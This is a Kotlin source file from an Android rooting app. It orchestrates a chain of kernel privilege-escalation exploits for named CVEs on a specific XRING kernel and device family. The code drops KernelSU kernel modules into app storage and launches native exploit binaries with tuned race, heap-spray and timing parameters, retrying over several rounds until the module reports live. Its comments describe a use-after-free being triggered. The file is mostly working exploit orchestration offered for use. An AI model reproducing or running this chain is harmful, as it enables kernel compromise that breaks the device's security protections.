package com.xring.o3.jailbreak.engine

import android.content.Context
import android.os.Build
import java.io.BufferedReader
import java.io.BufferedWriter
import java.io.File
import java.io.InputStreamReader
import java.nio.charset.StandardCharsets
import java.util.Locale
import kotlin.concurrent.thread

private const val ROUND_WATCH_TIMEOUT_MS = 15 * 60 * 1000L

/**
 * 纯 app 域提权编排器：不使用 Shizuku、不投递 /data/local/tmp、不借 shell 域。
 * 子进程直接以 App 自身 uid / SELinux untrusted_app 域运行（模型来自参考实现
 * XRING-CVE-2026-143204 的 MainActivity，三个 CVE 方案在此统一）。
 */
class PrivilegeEngine(private val context: Context) {

    data class RunResult(
        val success: Boolean,
        val exitCode: Int,
        val rounds: Int,
        val retained: Boolean = false,
    )

    fun kernelVersion(): String = System.getProperty("os.version") ?: ""

    /** 后台线程跑完整链，结束回调 RunResult。 */
    fun run(
        scheme: CveScheme,
        variant: KsuManagerVariant,
        onStageChange: (Map<StagePhase, StageState>) -> Unit = {},
        onDone: (RunResult) -> Unit,
    ) {
        thread(name = "xring-privilege-${scheme.id}") {
            val result = runChain(scheme, variant, onStageChange)
            onDone(result)
        }
    }

    private fun runChain(
        scheme: CveScheme,
        variant: KsuManagerVariant,
        onStageChange: (Map<StagePhase, StageState>) -> Unit,
    ): RunResult {
        // 双保险的第一道：App 层先复核内核与机型（原生 helper 内还有第二道）。
        val compat = checkDeviceCompat(Build.DEVICE, kernelVersion())
        if (compat.blocked) {
            LogBus.clear()
            LogBus.append("[-] 已拒绝执行：本工具只支持 *$TARGET_KERNEL_HINT 内核 + ${supportedDeviceLabel()} 机型")
            LogBus.append("[-] 当前内核=${kernelVersion()} 机型=${Build.DEVICE}")
            LogBus.append("[-] 硬编码的内核地址在其它内核上必然踩空并 panic，不做尝试")
            return RunResult(false, compatExitCode(compat), 0)
        }

        LogBus.append("[*] === 一键提权开始（纯 app 域，无 Shizuku） ===")
        LogBus.append("[*] 方案=${scheme.cveId} 变体=${variant.displayName}")
        LogBus.append("[*] ${scheme.primitive}")

        val libDir = requireNotNull(context.applicationInfo.nativeLibraryDir) { "nativeLibraryDir 为空" }
        val libs = when (val layout = scheme.helperLayout) {
            is HelperLayout.PerVariant -> listOf("$libDir/lib${layout.prefix}${variant.key}.so")
            is HelperLayout.Fixed -> layout.libs.map { "$libDir/lib$it.so" }
        }
        val missing = libs.filter { !File(it).exists() }
        if (missing.isNotEmpty()) {
            LogBus.append("[-] ABORT 缺少二进制 ${missing.joinToString { File(it).name }}")
            return RunResult(false, EXIT_DEPLOY_FAILED, 0)
        }

        // 资产原子落盘到 filesDir（App 域可写；UMH root helper 可读任意路径）。
        val filesDir = context.filesDir
        val ksuKo = File(filesDir, "ksu_variant.ko")
        writeAssetAtomic(scheme.moduleAsset(variant), ksuKo)
        val ksufdKo = File(filesDir, "ksufd_variant.ko")
        writeAssetAtomic(scheme.ksufdAsset(variant), ksufdKo)
        scheme.ksudAsset(variant)?.let { name ->
            writeAssetAtomic(name, File(filesDir, "ksud_staging"))
        }
        LogBus.append("[*] 模块就绪：${scheme.moduleAsset(variant)} (${ksuKo.length()}B) + ${scheme.ksufdAsset(variant)} (${ksufdKo.length()}B)")

        return when (scheme) {
            CveScheme.CVE_143204 -> run143204(scheme, variant, libs, ksuKo, ksufdKo, filesDir, onStageChange)
            else -> runSingle(scheme, libs.first(), filesDir, onStageChange)
        }
    }

    /** 98260 / 99491：单进程一把跑，内部重试由 exploit 自己完成。 */
    private fun runSingle(
        scheme: CveScheme,
        exploitBin: String,
        filesDir: File,
        onStageChange: (Map<StagePhase, StageState>) -> Unit,
    ): RunResult {
        val tracker = StageTracker(scheme)
        tracker.start()
        val pb = ProcessBuilder(listOf(exploitBin, "--run"))
            .directory(filesDir)
            .redirectErrorStream(true)
        pb.environment().clear()
        pb.environment().putAll(baseEnv(filesDir))
        // XRING_APP_MODE：无 tty 环境下 root 子进程确认身份即退出，避免主进程永久阻塞。
        pb.environment()["XRING_APP_MODE"] = "1"
        // App 域 staging：exploit 默认读 /data/local/tmp，这里用环境变量把它指向 filesDir
        // 里引擎原子落盘的模块（App 域写不了 /data/local/tmp，故走 env 覆盖）。
        pb.environment()["XRING_KSU_KO"] = File(filesDir, "ksu_variant.ko").absolutePath
        pb.environment()["XRING_KSUFD_KO"] = File(filesDir, "ksufd_variant.ko").absolutePath
        val ksudStaging = File(filesDir, "ksud_staging")
        if (ksudStaging.exists())
            pb.environment()["XRING_KSUD_STAGING"] = ksudStaging.absolutePath

        val p = runCatching { pb.start() }.getOrElse { e ->
            LogBus.append("[-] 启动 exploit 失败：${e.message}")
            return RunResult(false, -1, 1)
        }
        LogBus.append("[*] === exploit --run 启动 pid=${pidOf(p)} ===")
        val rc = pumpAndWatch(p, tracker, onStageChange = onStageChange)
        tracker.onExit(rc)
        val success = tracker.successLine != null
        LogBus.append("[*] 退出 rc=$rc 成功标记=${tracker.successLine ?: "无"}")
        return RunResult(success, rc, 1)
    }

    /**
     * 143204：自动多轮重试（参考实现 6 轮），每轮换端口段与 CPU 组合避免
     * TIME_WAIT/端口驻留冲突；上一轮子进程仍驻留（pause_retain）时绝不 kill、不叠跑。
     */
    private fun run143204(
        scheme: CveScheme,
        variant: KsuManagerVariant,
        libs: List<String>,
        ksuKo: File,
        ksufdKo: File,
        filesDir: File,
        onStageChange: (Map<StagePhase, StageState>) -> Unit,
    ): RunResult {
        val umhBin = libs[0]
        val helperLib = libs[1]
        val loaderBin = libs[2]
        LogBus.append("[*] 影子表加载器：$loaderBin")

        // 短路径 helper（上游伪造页 helper path 上限 95 字节）。
        val helperShort = File(filesDir, "uh")
        copyExecAtomic(File(helperLib), helperShort)
        if (helperShort.absolutePath.length > 95) {
            LogBus.append("[-] ABORT helper 路径过长：${helperShort.absolutePath}")
            return RunResult(false, EXIT_DEPLOY_FAILED, 0)
        }
        // helper 的兜底约定：按自身目录找 libksuloader.so（.paths 缺失时生效）。
        copyExecAtomic(File(loaderBin), File(filesDir, "libksuloader.so"))

        // 143204 profile 按内核 build 选表：lhasa（abogki587179908）用专属 profile，
        // 其余 GKI build 用 violin profile。两者结构偏移一致，只有 release 与 sym_* 不同。
        val profileAsset =
            if (kernelVersion().endsWith("-abogki587179908-4k")) "uar_profile_lhasa.json"
            else "uar_profile.json"
        val profileFile = File(filesDir, "uar_profile.json")
        writeAssetAtomic(profileAsset, profileFile)
        LogBus.append("[*] 143204 profile=$profileAsset")

        val marker = File(filesDir, "ksu_marker.txt")
        val pathsFile = File(marker.absolutePath + ".paths")
        writeTextAtomic(
            pathsFile,
            listOf(loaderBin, ksuKo.absolutePath, ksufdKo.absolutePath).joinToString("\n") + "\n",
        )

        val externalLogDir = (context.getExternalFilesDir(null) ?: filesDir).apply { mkdirs() }
        val delays = listOf("75", "75", "50", "90", "60", "75")
        val portShifts = listOf(0, 1000, 2000, 3000, 4000, 5000)

        for (round in 1..scheme.autoRounds) {
            if (marker.exists()) marker.delete()
            val slideFile = File(marker.absolutePath + ".slide")
            if (slideFile.exists()) slideFile.delete()

            val portShift = portShifts[(round - 1) % portShifts.size]
            val env = linkedMapOf<String, String>(
                "UAR_UNLOAD_GUARD" to "0",
                "UAR_EXIT_AFTER_DONE" to "1",
                "PORT_SHIFT" to portShift.toString(),
                "STAGE_BANDS" to "1",
                "DELAY_US" to delays[(round - 1) % delays.size],
                "COOL_MS" to "0",
                "STORM_TIMERS" to "6000",
                "STORM_LEAD_US" to "15000",
                "STORM_SEND_BEFORE_US" to "80",
                "LEAK_ATTEMPTS" to "32",
                "GATE_ATTEMPTS" to "32",
                "LEAD_US" to "100",
                "Q_REL_PRE" to "1",
                "LANE_SPIN_GO" to "1",
                "Q_WAKE_FIRST" to "1",
                "DECOY_INCOMPLETE_RETRY" to "1",
            )
            if (round % 2 == 1) env["NO_ROT"] = "1"
            LogBus.append("")
            LogBus.append("========== 第 $round/${scheme.autoRounds} 轮 portShift=$portShift delay=${env["DELAY_US"]} ==========")

            val roundLogFile = File(externalLogDir, "chain_round_$round.log")
            val pb = ProcessBuilder(
                listOf(
                    umhBin,
                    "--profile", profileFile.absolutePath,
                    "--helper", helperShort.absolutePath,
                    "--marker", marker.absolutePath,
                ),
            )
                .directory(filesDir)
                .redirectErrorStream(true)
            pb.environment().clear()
            pb.environment().putAll(baseEnv(filesDir))
            pb.environment().putAll(env)

            val p = runCatching { pb.start() }.getOrElse { e ->
                LogBus.append("[-] 启动链二进制失败：${e.message}")
                return RunResult(false, -1, round)
            }
            val tracker = StageTracker(scheme)
            tracker.start()
            val rc = pumpAndWatch(p, tracker, roundLogFile, onStageChange)
            tracker.onExit(rc)

            val markerText = readMarkerSafe(marker)
            val live = tracker.successLine != null || markerText.contains("RESULT=KSU_LIVE")
            LogBus.append("[*] 第 $round 轮退出 rc=$rc KSU_LIVE=$live")
            summarizeMarker(markerText)?.let { LogBus.append(it) }

            if (live) {
                LogBus.append("[+] 全链完成：KernelSU 内核模块已 Live（${variant.displayName} 变体）")
                return RunResult(true, rc, round)
            }
            if (p.isAlive) {
                // 驻留保护：悬垂 socket 仍被引用，kill 会触发 UAF 二次释放。
                LogBus.append("[!] 第 $round 轮进程仍在驻留保护中，不 kill、不叠跑；建议正常重启设备后再试。")
                return RunResult(false, rc, round, retained = true)
            }
            if (markerText.contains("KEEPER_UNAVAILABLE")) {
                LogBus.append("[-] keeper 进程不可用，已停止自动重试。")
                return RunResult(false, rc, round)
            }
            if (round < scheme.autoRounds) {
                LogBus.append("[*] 本轮未命中，3 秒后自动换参数进入第 ${round + 1} 轮…")
                Thread.sleep(3000)
            }
        }
        LogBus.append("[!] ${scheme.autoRounds} 轮自动重试均未完成全链；若仍要重试，建议正常重启设备后再点击「开始提权」。")
        return RunResult(false, -1, scheme.autoRounds)
    }

    /** pump 线程持续排空 stdout/stderr（管道永不堵塞），逐行喂日志总线与阶段追踪器。 */
    private fun pumpAndWatch(
        p: Process,
        tracker: StageTracker,
        roundLogFile: File? = null,
        onStageChange: (Map<StagePhase, StageState>) -> Unit = {},
    ): Int {
        val startMs = android.os.SystemClock.elapsedRealtime()
        val pump = thread(name = "xring-pump") {
            runCatching {
                val writer = roundLogFile?.let { BufferedWriter(it.writer(), 16384) }
                BufferedReader(InputStreamReader(p.inputStream, StandardCharsets.UTF_8)).use { br ->
                    var sinceFlush = 0
                    var line = br.readLine()
                    while (line != null) {
                        val dtMs = android.os.SystemClock.elapsedRealtime() - startMs
                        writer?.write(String.format(Locale.US, "[+%6.3fs] %s", dtMs / 1000.0, line))
                        writer?.newLine()
                        sinceFlush++
                        val interesting = tracker.observe(line) != null ||
                            line.contains("KSU_") || line.contains("FAILSTOP") ||
                            line.contains("RESULT=") || line.contains("PAUSE_RETAIN")
                        onStageChange(tracker.snapshot())
                        if (writer != null && (sinceFlush >= 20 || interesting)) {
                            writer.flush()
                            sinceFlush = 0
                        }
                        LogBus.append(line)
                        line = br.readLine()
                    }
                }
                roundLogFile?.let { runCatching { it.writeText("") } }
            }.onFailure { e ->
                LogBus.append("[!] 日志读取结束：${e.javaClass.simpleName} ${e.message}")
            }
        }

        val deadline = System.currentTimeMillis() + ROUND_WATCH_TIMEOUT_MS
        while (p.isAlive && System.currentTimeMillis() < deadline) {
            Thread.sleep(1000)
        }
        val alive = p.isAlive
        pump.join(15000)
        if (alive) return -1
        return runCatching { p.exitValue() }.getOrDefault(-1)
    }

    private fun baseEnv(filesDir: File): Map<String, String> = linkedMapOf(
        "PATH" to "/system/bin:/system/xbin:/vendor/bin",
        "HOME" to filesDir.absolutePath,
        "TMPDIR" to filesDir.absolutePath,
    )

    private fun supportedDeviceLabel(): String =
        (SUPPORTED_DEVICES + EXTRA_O3_DEVICES).joinToString("/")

    private fun pidOf(p: Process): Int = runCatching {
        p.pid().toInt()
    }.getOrDefault(-1)

    private fun writeAssetAtomic(assetName: String, dst: File) {
        val tmp = File(dst.parentFile, dst.name + ".tmp")
        context.assets.open(assetName).use { input ->
            tmp.outputStream().use { out -> input.copyTo(out) }
        }
        if (!tmp.renameTo(dst)) {
            if (dst.exists()) dst.delete()
            tmp.renameTo(dst)
        }
    }

    private fun copyExecAtomic(src: File, dst: File) {
        val tmp = File(dst.parentFile, dst.name + ".tmp")
        src.inputStream().use { input ->
            tmp.outputStream().use { out -> input.copyTo(out) }
        }
        if (!tmp.renameTo(dst)) {
            if (dst.exists()) dst.delete()
            tmp.renameTo(dst)
        }
        dst.setExecutable(true, false)
        dst.setReadable(true, false)
    }

    private fun writeTextAtomic(file: File, text: String) {
        val tmp = File(file.parentFile, file.name + ".tmp")
        tmp.writeText(text, StandardCharsets.UTF_8)
        if (!tmp.renameTo(file)) {
            if (file.exists()) file.delete()
            tmp.renameTo(file)
        }
    }

    private fun readMarkerSafe(marker: File): String {
        if (!marker.exists()) return ""
        return runCatching {
            val len = marker.length().coerceAtMost(65536L).toInt()
            val bytes = marker.inputStream().use { inp ->
                val b = ByteArray(len)
                var off = 0
                while (off < b.size) {
                    val n = inp.read(b, off, b.size - off)
                    if (n <= 0) break
                    off += n
                }
                b.copyOf(off)
            }
            String(bytes, StandardCharsets.UTF_8).replace("\u0000", "")
        }.getOrDefault("")
    }

    private fun summarizeMarker(text: String): String? {
        if (text.isBlank()) return null
        val keep = text.lines().filter { l ->
            l.startsWith("CTX=") || l.startsWith("ROOT_KEEPER=") || l.startsWith("ENFORCE_") ||
                l.startsWith("LOADER_") || l.startsWith("MODULE_LIVE_") || l.startsWith("KSUFD_") ||
                l.startsWith("RESULT=") || l.startsWith("BLACKLIST_")
        }
        return if (keep.isEmpty()) null else "[marker 摘要]\n" + keep.joinToString("\n")
    }
}
